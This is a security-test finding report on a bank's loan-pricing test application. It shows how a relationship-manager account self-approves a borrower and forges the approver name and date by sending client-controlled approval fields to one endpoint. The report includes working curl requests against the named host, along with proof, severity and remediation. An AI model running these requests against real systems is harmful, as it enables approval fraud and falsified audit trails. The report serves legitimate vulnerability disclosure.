# CAND-05 — Business Logic: Maker-Checker Bypass — RM Self-Approves Own Borrower via Client-Controlled Approval Fields

## Summary
A normal RM account `C57709` can self-approve any borrower in their own scope by directly calling `ActionRAROC_BORROWERCreateOrUpdate` with client-controlled approval fields: `STATUS='APPROVED'`, `ISAPPROVED=true`, `APPROVEDBY='Parth Solanki -Ext'`, `APPROVEDON='2026-12-02T10:00:00Z'`. Tested on borrower `261` (in caller's 9-record list, original `STATUS=DRAFT`, `ISAPPROVED=false`, `APPROVEDBY=''`, `APPROVEDON='1900-01-01T00:00:00'`, `RATIONALE='Hi Pls approve'`). Server accepted all four fields; read-back confirmed `APPROVED/true/'Parth Solanki -Ext'/'2026-12-02T10:00:00Z'`. Reverted to original values and confirmed `DRAFT/false/empty/1900-01-01` with `RATIONALE` restored. The UI gates Approve/SendBack/SendToCredit buttons behind `DataActionRISK`/`DataActionRM` boolean flags (client-side only), but the underlying CreateOrUpdate action accepts the full borrower record including approval fields from any authenticated user.

## Severity
**CVSS 3.1: 7.1 (High)** — `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N`
- Attack vector: Network (authenticated API)
- Attack complexity: Low
- Privileges required: Low (valid RM session)
- User interaction: None
- Scope: Unchanged
- Confidentiality: None
- Integrity: High (breaks the approval workflow — RM can approve own deals without credit review)
- Availability: None

Rationale: The RAROC workflow implies a maker-checker process: RM creates/submits (DRAFT), Credit reviews, then approves. The Credit Dashboard (`RAROCCreditDashboard`) shows borrowers where `CREDIT=current user`, implying a separate credit-approval role. Self-approval by the RM bypasses this control entirely, allowing an RM to mark their own deals as approved with a fabricated approver name and timestamp. This is a high-integrity business-logic impact.

## Steps to Reproduce
**Prerequisites:** Valid RM session (account `C57709`), `X-CSRFToken` from `crf` cookie, borrower ID in caller's scope (e.g., 261).

```bash
# 1. Read borrower 261 (confirm DRAFT)
curl -k -X POST "https://osuat.rbl.bank.in/RiskBasedPricing/screenservices/RiskBasedPricing/RAROC/RarocBorrowerReAssignDetail/ScreenDataSetGetRarocBorrowerByID" \
  -H "Content-Type: application/json; charset=utf-8" \
  -H "Accept: application/json" \
  -H "X-CSRFToken: <TOKEN_FROM_CRF_COOKIE>" \
  -d '{
    "versionInfo": {"moduleVersion": "ShkRI3memo+Q0AnfP6Wpdw", "apiVersion": "IhHnvIKxTtzW9eLIN6M_aQ"},
    "viewName": "RAROC.RarocBorrowerReAssignDetail",
    "screenData": {"variables": {"RarocBorrowerId": "261", "_rarocBorrowerIdInDataFetchStatus": 1}},
    "inputParameters": {},
    "clientVariables": {"LastURL": "", "IUserCode": "C57709", "EMPCODE": "", "Username": "Parth Solanki -Ext", "IUserID": 39848}
  }'

# 2. Self-approve: POST full record with approval fields
curl -k -X POST "https://osuat.rbl.bank.in/RiskBasedPricing/screenservices/RiskBasedPricing/RAROC/RarocBorrowerReAssignDetail/ActionRAROC_BORROWERCreateOrUpdate" \
  -H "Content-Type: application/json; charset=utf-8" \
  -H "Accept: application/json" \
  -H "X-CSRFToken: <TOKEN_FROM_CRF_COOKIE>" \
  -d '{
    "versionInfo": {
      "moduleVersion": "ShkRI3memo+Q0AnfP6Wpdw",
      "apiVersion": "jQzozhAmi8QdDIPW6TWHeA"
    },
    "viewName": "RAROC.RarocBorrowerReAssignDetail",
    "inputParameters": {
      "Source": {
        "ID": "261",
        "IMAC_ID": "31025",
        "CIF": "",
        "PAN": "",
        "LEI": "",
        "BORROWERNAME": "POPULAR VEHICLES AND SERVICES LIMITED",
        "GROUPID": "",
        "GROUPNAME": "Kuttukaran Group",
        "BORROWERINTERNALRATING": "6",
        "BORROWEREXTERNALRATING": "3",
        "RELATIONSHIPMANAGER": "Amitkumar Girkar",
        "CREDIT": "36991",
        "BUSINESSSEGMENT": "1",
        "TOTALEXPOSURE": "3300000000",
        "UPDATEDBY": "",
        "UPDATEDON": "2026-09-09T07:21:29.659Z",
        "CREATEDBY": "",
        "CREATEDDON": "2026-11-17T09:18:50.037Z",
        "APPROVEDBY": "Parth Solanki -Ext",
        "APPROVEDON": "2026-12-02T10:00:00Z",
        "STATUS": "APPROVED",
        "OPEXBSGSEG": "8",
        "HURDLERATE": "0",
        "RAROCCALC": "0",
        "RATIONALE": "Hi Pls approve",
        "ISAPPROVED": true,
        "RMCOMMENTS": "",
        "CREDITCOMMENTS": "",
        "TOTALINCOME": "8.06",
        "TOTALEAD": "3300000000",
        "TOTALEXPECTEDLOSS": "0.74",
        "TOTALECONOMICCAPITAL": "11.385",
        "TOTALEXPENSE": "5.4631724",
        "TTLRETURN": "-321.94",
        "TTLRISKADJUSTEDRETURN": "-322.68",
        "CAAMOUNT": "350000",
        "CASPREAD": "0.05",
        "CAINCOME": "17500",
        "SAAMOUNT": "450000",
        "SASPREAD": "0.03",
        "SAINCOME": "13500",
        "TDAMOUNT": "200000",
        "TDSPREAD": "0.02",
        "TDINCOME": "4000",
        "OTHERINCOME": "50000",
        "OTHERINCOMEDESC": "Insurance",
        "SENSITIVESECTOR": "2",
        "SHORTTERMEXTRATING": "0",
        "TDTENORBUCKET": "0",
        "FXRATE": "0",
        "FXREVENUE": "0",
        "FXREVENUECALC": "0",
        "RATINGAGENCYID": "0"
      }
    }
  }'

# 3. Read-back to confirm approval persisted
# (repeat step 1)

# 4. Revert to original DRAFT state
# (repeat step 2 with original field values)
```

**Expected (vulnerable):** HTTP 200 on write; read-back shows `STATUS=APPROVED`, `ISAPPROVED=true`, `APPROVEDBY='Parth Solanki -Ext'`, `APPROVEDON='2026-12-02T10:00:00Z'`. Revert restores original.

**Fixed behavior:** HTTP 400/403 — server validates that status transitions follow the workflow (DRAFT → SUBMITTED → APPROVED by CREDIT role only) and that `APPROVEDBY`/`APPROVEDON` are server-set, not client-supplied.

## Proof of Impact
**Oracle type:** `deterministic_diff` — Before: `STATUS=DRAFT`, `ISAPPROVED=false`, `APPROVEDBY=''`, `APPROVEDON='1900-01-01T00:00:00'`. After write: `STATUS=APPROVED`, `ISAPPROVED=true`, `APPROVEDBY='Parth Solanki -Ext'`, `APPROVEDON='2026-12-02T10:00:00Z'`. Revert: all four fields restored to original. Re-verified fresh: same sequence works, final state original.

Read-after-write response (truncated):
```json
{
  "data": {
    "List": {
      "List": [{
        "RAROC_BORROWER": {
          "ID": "261",
          "STATUS": "APPROVED",
          "ISAPPROVED": true,
          "APPROVEDBY": "Parth Solanki -Ext",
          "APPROVEDON": "2026-12-02T10:00:00Z",
          ...
        }
      }]
    }
  }
}
```

## Impact
- **Approval workflow bypass:** RM can approve own deals without credit review, defeating the maker-checker control.
- **Fabricated audit trail:** `APPROVEDBY` and `APPROVEDON` are client-controlled — an RM can impersonate any approver and backdate approvals.
- **Chaining:** Same endpoint enables CAND-06 (cross-owner write on any borrower, including status change).
- **Regulatory risk:** Approved deals feed into capital calculations and regulatory reporting; self-approved deals lack independent credit scrutiny.

## Remediation
1. **Server-side workflow enforcement:** `ActionRAROC_BORROWERCreateOrUpdate` must validate status transitions:
   - Only `CREDIT` role can set `STATUS=APPROVED` / `ISAPPROVED=true`
   - `APPROVEDBY` and `APPROVEDON` must be set by server (current user + timestamp), not accepted from client
   - RM role can only set `STATUS=DRAFT` or `SUBMITTED` (if such a state exists)
2. **Remove approval fields from client record:** The `Source` input should not include `STATUS`, `ISAPPROVED`, `APPROVEDBY`, `APPROVEDON` — use separate server actions for workflow transitions (Submit, Approve, SendBack) with role checks.
3. **Platform-level:** OutSystems server actions generated from "CreateOrUpdate" entities should not expose workflow/audit fields as client-writable — audit fields must be server-managed.

## References
- Validation record: `targets/rbl-uat/state/validations/CAND-05.json` (verdict CONFIRMED, oracle deterministic_diff)
- Related: CAND-06 (same endpoint, cross-owner write), CAND-02 (cross-owner read)
- Evidence: `targets/rbl-uat/recon/status_test_261.json` (full write/read/revert sequence), `targets/rbl-uat/recon/borrower261.json` (original record)
